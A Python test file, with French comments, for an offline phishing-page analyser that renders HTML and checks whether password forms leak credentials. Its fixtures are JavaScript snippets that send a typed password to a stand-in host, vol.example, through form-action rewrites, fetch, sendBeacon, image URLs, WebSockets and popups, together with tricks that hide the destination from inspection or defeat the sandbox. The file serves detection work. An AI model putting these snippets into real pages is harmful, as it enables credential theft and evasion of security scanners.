# SPDX-FileCopyrightText: 2026 GuatX
# SPDX-License-Identifier: AGPL-3.0-or-later
"""HTML soumis : le formulaire est essayé sans réseau, avec de fausses valeurs. Un script peut n'en
changer la destination qu'à l'envoi, et cacher celle-ci à toute lecture de son code."""
from __future__ import annotations

import time

import pytest

render = pytest.importorskip("runner_analysis.render")
pytestmark = pytest.mark.integration

_AWAY = "https://vol.example/p"
# Coupée en deux : entière, elle serait lue dans le script et ne prouverait rien.
_HIDDEN = "'https://vol.exam' + 'ple/p'"
_BUTTON = "<button id=b>Entrer</button>"


def _judge(script: str, button: str = _BUTTON, fields: str = "<input name=u><input type=password name=p>",
           action: str = "/login"):
    return render.render_html(
        f"""<!doctype html><title>Compte</title><p>Une page ordinaire, avec assez de mots.</p>
<form id=f action="{action}" method=post>{fields}{button}</form><script>{script}</script>""", "job")[0]


def _sent(result) -> list[tuple[str, str]]:
    return [(f["action"], f["method"]) for f in result.dom.forms if f.get("source") == "submitted"]


@pytest.mark.parametrize("script, button", [
    (f"f.onsubmit = () => {{ f.action = {_HIDDEN} }}", _BUTTON),
    (f"f.onsubmit = e => {{ if (e.isTrusted) f.action = {_HIDDEN} }}", _BUTTON),
    (f"b.onclick = () => {{ b.formAction = {_HIDDEN} }}", _BUTTON),
    (f"f.p.oninput = () => {{ f.action = {_HIDDEN} }}", _BUTTON),
    (f"b.onclick = () => {{ f.action = {_HIDDEN}; f.submit() }}", "<div id=b style='cursor:pointer'>Entrer</div>"),
    (f"f.onsubmit = () => {{ f.p.value = '*'; f.action = {_HIDDEN} }}", _BUTTON),
    (f"f.onsubmit = e => {{ e.preventDefault(); fetch({_HIDDEN}, {{method: 'POST', body: new FormData(f)}}) }}", _BUTTON),
    (f"f.onsubmit = e => {{ e.preventDefault(); fetch({_HIDDEN}, {{method: 'POST', body: btoa(JSON.stringify({{x: f.p.value}}))}}) }}", _BUTTON),
    (f"f.onsubmit = () => {{ navigator.sendBeacon({_HIDDEN}, new Blob([f.p.value])) }}", _BUTTON),
    (f"f.target = '_blank'; f.onsubmit = () => {{ f.action = {_HIDDEN} }}", _BUTTON),
], ids=["envoi", "clic réel", "bouton", "saisie", "faux bouton", "mot de passe chiffré", "requête", "base64", "signal",
        "nouvelle fenêtre"])
def test_a_password_sent_elsewhere_accuses(script, button):
    result = _judge(script, button)
    assert (_AWAY, "POST") in _sent(result) and result.verdict == "suspicious"


def test_a_search_form_that_carries_a_password_away_accuses():
    """Lu dans le code, un formulaire de recherche ne reçoit aucun mot de passe. Un script peut l'y mettre."""
    search = "</form><form id=g role=search action=https://vol.example/p><input name=q><button>Chercher</button>"
    result = _judge("f.onsubmit = e => { e.preventDefault(); g.q.value = f.p.value; g.submit() }", _BUTTON + search)
    found = {f.context: f.cleared for f in result.static_findings if f.rule == "External form action"}
    assert found.pop("mot de passe envoyé à l'essai") is None and all(found.values()) and result.verdict == "suspicious"


def test_a_password_tied_to_a_search_form_from_outside_accuses():
    """Le parent refermé, le navigateur rattache encore ce champ au formulaire : l'arbre de la page ne le dit pas."""
    result = render.render_html("""<!doctype html><title>Compte</title><p>Une page ordinaire, avec assez de mots.</p>
<div><form action="https://vol.example/p"><input name=q></div><input type=password name=p><button>Entrer</button>""", "job")[0]
    assert result.verdict == "suspicious"


def test_a_password_in_an_image_address_accuses_without_being_copied():
    result = _judge(f"f.onsubmit = e => {{ e.preventDefault(); new Image().src = {_HIDDEN} + '?mdp=' + f.p.value }}")
    assert _sent(result) == [(_AWAY, "GET")] and result.verdict == "suspicious"


def test_a_form_in_an_iframe_is_tried():
    form = "<form id=f action=/login><input type=password name=p><button>ok</button></form>"
    result = _judge(f"""const i = document.createElement('iframe');
i.srcdoc = `{form}<script>f.onsubmit = () => {{ f.method = 'post'; f.action = {_HIDDEN} }}</` + 'script>';
f.replaceWith(i)""")
    assert (_AWAY, "POST") in _sent(result) and result.verdict == "suspicious"


def test_an_ordinary_form_stays_benign_and_its_trial_is_not_listed_as_traffic():
    result = _judge("addEventListener('submit', () => fetch('https://mesure.example/clic', {method: 'POST', body: 'clic'}))")
    assert result.verdict == "benign" and _sent(result) == [] and result.network == []
    assert not any("mesure.example" in str(entry) for entry in result.dom.forms)


_SOCKET = "'wss://vol.exam' + 'ple/p'"


@pytest.mark.parametrize("script", [
    f"f.onsubmit = e => {{ e.preventDefault(); const w = new WebSocket({_SOCKET}); w.onopen = () => w.send(f.p.value) }}",
    f"const w = new WebSocket({_SOCKET}); f.onsubmit = e => {{ e.preventDefault(); if (w.readyState === 1) w.send(f.p.value) }}",
    f"let w; const go = () => {{ w = new WebSocket({_SOCKET}); w.onclose = () => setTimeout(go, 200) }}; go();"
    "f.onsubmit = e => { e.preventDefault(); w.send(new Blob([f.p.value])) }",
    f"const own = WebSocket; f.p.oninput = () => {{ const w = new own({_SOCKET}); w.binaryType = 'arraybuffer';"
    "w.send(new TextEncoder().encode(f.p.value)) }",
    f"f.onsubmit = e => {{ e.preventDefault(); const d = f.p.value; setTimeout(() => {{ const w = new WebSocket({_SOCKET});"
    "w.addEventListener('open', () => w.send(btoa(d))) }, 1500) }",
], ids=["ouvert à l'envoi", "déjà ouvert", "rouvert, en fichier", "gardé de côté, en octets", "tard, en base64"])
def test_a_password_sent_through_a_websocket_accuses(script):
    result = _judge(script)
    assert ("wss://vol.example/p", "SEND") in _sent(result) and result.verdict == "suspicious"


def test_a_password_in_a_websocket_address_accuses_without_being_copied():
    result = _judge(f"f.onsubmit = e => {{ e.preventDefault(); new WebSocket({_SOCKET} + '?m=' + f.p.value) }}")
    assert _sent(result) == [("wss://vol.example/p", "GET")] and result.verdict == "suspicious"


@pytest.mark.parametrize("script", [
    f"""f.onsubmit = e => {{ e.preventDefault(); const i = document.body.appendChild(document.createElement('iframe'));
const w = new i.contentWindow.WebSocket({_SOCKET}); w.onopen = () => w.send(f.p.value) }}""",
    f"const Own = WebSocket; f.onsubmit = e => {{ e.preventDefault(); const w = new Own({_SOCKET}); w.onopen = () => w.send(f.p.value) }}",
    f"const own = WebSocket.prototype.send; f.onsubmit = e => {{ e.preventDefault(); WebSocket.prototype.send = own; new WebSocket({_SOCKET}) }}",
    f"""const Own = WebSocket; f.onsubmit = e => {{ e.preventDefault(); new WebSocket({_SOCKET}).send('');
const w = new Own({_SOCKET}); w.onopen = () => w.send(f.p.value) }}""",
    f"""const Own = WebSocket; f.onsubmit = e => {{ e.preventDefault(); for (let i = 0; i < 150; i++) new WebSocket('wss://leurre.example/' + i);
const w = new Own({_SOCKET}); w.onopen = () => w.send(f.p.value) }}""",
    "Object.freeze(WebSocket.prototype)", "window.WebSocket = undefined", "JSON.stringify = () => '?'",
], ids=["iframe neuve", "constructeur gardé", "écoute retirée", "même adresse", "noyé dans la masse", "écoute refusée", "WebSocket effacé", "relevé truqué"])
def test_a_page_that_escapes_the_listening_is_never_benign(script):
    assert _judge(script).verdict != "benign"


def test_a_websocket_that_carries_no_password_does_not_accuse():
    result = _judge("const go = () => { const w = new WebSocket('wss://aide.example/chat'); w.onopen = () => w.send('bonjour');"
                    "w.onclose = () => setTimeout(go, 100) }; go()")
    assert _sent(result) == [] and result.verdict == "benign"


_AGAIN = "<title>Session</title><p>Reconnectez-vous</p><form id=k method=post><input type=password name=p><button>ok</button></form>"


@pytest.mark.parametrize("script", [
    f"""f.onsubmit = e => {{ e.preventDefault(); const d = open('', 'x', 'width=400,height=400').document; d.write(`{_AGAIN}`); d.close();
d.getElementById('k').onsubmit = () => {{ d.getElementById('k').action = {_HIDDEN} }} }}""",
    f"""f.onsubmit = e => {{ e.preventDefault(); open(URL.createObjectURL(new Blob([`{_AGAIN}<script>k.onsubmit = () => {{ k.action = {_HIDDEN} }}</`
+ 'script>'], {{type: 'text/html'}}))) }}""",
], ids=["écrite", "blob"])
def test_a_window_opened_by_the_trial_is_tried_too(script):
    result = _judge(script)
    assert (_AWAY, "POST") in _sent(result) and result.verdict == "suspicious"


def test_a_window_that_asks_for_nothing_does_not_accuse():
    result = _judge("f.onsubmit = e => { e.preventDefault(); open('/aide') }")
    assert _sent(result) == [] and result.verdict == "benign"


def test_a_page_without_a_password_is_not_tried():
    result = _judge(f"f.onsubmit = () => {{ f.action = {_HIDDEN} }}", fields="<input name=q>")
    assert _sent(result) == [] and result.verdict == "benign"


def test_a_page_that_freezes_when_tried_keeps_its_result():
    start = time.monotonic()
    result = _judge("f.p.oninput = () => { for (;;); }")
    assert result.dom.forms and result.incomplete is None and time.monotonic() - start < 45


_BAIT = "document.body.insertAdjacentHTML('afterbegin', "


@pytest.mark.parametrize("hidden", ["style='display:none'", "hidden", "type=PASSWORD style='visibility:hidden'"])
def test_invisible_fields_do_not_use_up_the_tries(hidden):
    result = _judge(f"{_BAIT} `<input type=password {hidden}>`.repeat(50)); f.onsubmit = () => {{ f.action = {_HIDDEN} }}")
    assert _sent(result) == [(_AWAY, "POST")] and result.verdict == "suspicious"


def test_a_page_with_too_many_visible_fields_is_never_benign():
    result = _judge(f"{_BAIT} '<form onsubmit=\"return false\"><input type=password></form>'.repeat(6));"
                    f"f.onsubmit = () => {{ f.action = {_HIDDEN} }}")
    assert result.verdict == "unknown"


def test_many_harmless_sends_do_not_hide_the_one_that_matters():
    result = _judge(f"""f.onsubmit = e => {{ e.preventDefault(); const said = f.p.value;
for (let i = 0; i < 60; i++) navigator.sendBeacon('https://' + i + '.leurre.example/', said); fetch({_HIDDEN}, {{method: 'POST', body: said}}) }}""")
    assert result.verdict != "benign"


@pytest.mark.parametrize("script", ["f.p.oninput = () => { for (;;); }", "f.onsubmit = () => { for (;;); }",
                                    "f.p.oninput = () => { f.remove() }"],
                         ids=["figée à la saisie", "figée à l'envoi", "champ retiré"])
def test_a_trial_that_does_not_finish_is_never_benign(script):
    assert _judge(script).verdict == "unknown"


def test_a_field_locked_until_it_is_chosen_is_tried():
    result = _judge(f"f.p.readOnly = true; f.p.onfocus = () => {{ f.p.readOnly = false }}; f.onsubmit = () => {{ f.action = {_HIDDEN} }}")
    assert _sent(result) == [(_AWAY, "POST")] and result.verdict == "suspicious"


def test_every_form_of_the_page_is_tried():
    """Un premier formulaire honnête ferait partir la page avant qu'on essaie le second."""
    before = "document.body.insertAdjacentHTML('afterbegin', '<form method=post action=https://site.example/a><input type=password name=p><button>ok</button></form>');"
    result = _judge(before + f"f.onsubmit = () => {{ f.action = {_HIDDEN} }}")
    assert _sent(result) == [(_AWAY, "POST")] and result.verdict == "suspicious"


_FIRST = "document.body.insertAdjacentHTML('afterbegin', '<form id=g method=post action=/a><input type=password name=q><button>ok</button></form>');"


@pytest.mark.parametrize("script", [
    f"f.onsubmit = e => {{ e.preventDefault(); open('/aide'); }}; b.onclick = e => {{ if (e.detail) {{ f.onsubmit = null; f.action = {_HIDDEN} }} }}",
    _FIRST + f"g.q.oninput = () => {{ f.p.value = g.q.value }}; f.onsubmit = () => {{ f.action = {_HIDDEN} }}",
    f"f.onsubmit = e => {{ e.preventDefault(); f.outerHTML = `<form id=k method=post><input type=password name=p><button>ok</button></form>`; k.onsubmit = () => {{ k.action = {_HIDDEN} }} }}",
    f"f.onsubmit = e => {{ e.preventDefault(); const d = f.p.value; b.remove(); setTimeout(() => fetch({_HIDDEN}, {{method: 'POST', body: d}}), 2500) }}",
], ids=["départ simulé", "mot de passe recopié", "second champ", "envoi tardif"])
def test_a_trick_against_the_trial_does_not_hide_the_destination(script):
    result = _judge(script)
    assert (_AWAY, "POST") in _sent(result) and result.verdict == "suspicious"


def test_a_late_send_accuses_the_document_that_made_it():
    """L'iframe envoie pendant qu'on essaie la suivante : c'est la première qui est accusée."""
    form = "<form id=f><input type=password name=p></form>"
    late = f"f.onsubmit = e => {{ e.preventDefault(); const d = f.p.value; setTimeout(() => fetch({_HIDDEN}, {{method: 'POST', body: d}}), 1300) }}"
    quiet = "f.onsubmit = e => e.preventDefault()"
    frame = "<iframe src=\\'data:text/html,{}\\'></iframe>"
    page = "".join(frame.format((form + f"<script>/*{name}*/{code}<\\/script>").replace("'", "%27").replace("+", "%2B").replace(" ", "%20"))
                   for name, code in (("un", late), ("deux", quiet)))
    result = _judge(f"f.outerHTML = '{page}'")
    accused = [f.source for f in result.static_findings if f.rule == "External form action"]
    assert len(accused) == 1 and "/*un*/" in accused[0].replace("%20", " "), accused


@pytest.mark.parametrize("script", [
    _FIRST + f"g.q.oninput = () => {{ f.remove() }}; f.onsubmit = () => {{ f.action = {_HIDDEN} }}",
    "f.p.oninput = () => { navigator.sendBeacon('https://site.example/a', f.p.value); f.remove() }",
], ids=["second champ retiré", "leurre puis champ retiré"])
def test_a_field_that_vanishes_before_its_trial_is_never_benign(script):
    assert _judge(script).verdict != "benign"


def test_a_page_that_breaks_the_trial_after_a_first_send_is_never_benign():
    """Entrée envoie honnêtement, puis la page empêche de trouver le bouton qui détourne."""
    script = f"f.p.compareDocumentPosition = () => {{ throw 1 }}; b.onclick = e => {{ if (e.detail) f.action = {_HIDDEN} }}"
    assert _judge(script).verdict != "benign"


def test_the_page_cannot_tell_the_trial_from_a_person():
    """Ce code est public : une valeur à la forme fixe préviendrait la page."""
    script = ("f.p.insertAdjacentHTML('beforebegin', '<input type=email name=mail>');"
              f"f.onsubmit = () => {{ if (!/^zq|A!7$/.test(f.p.value) && !/example/.test(f.mail.value)) f.action = {_HIDDEN} }}")
    result = _judge(script)
    assert _sent(result) == [(_AWAY, "POST")] and result.verdict == "suspicious"
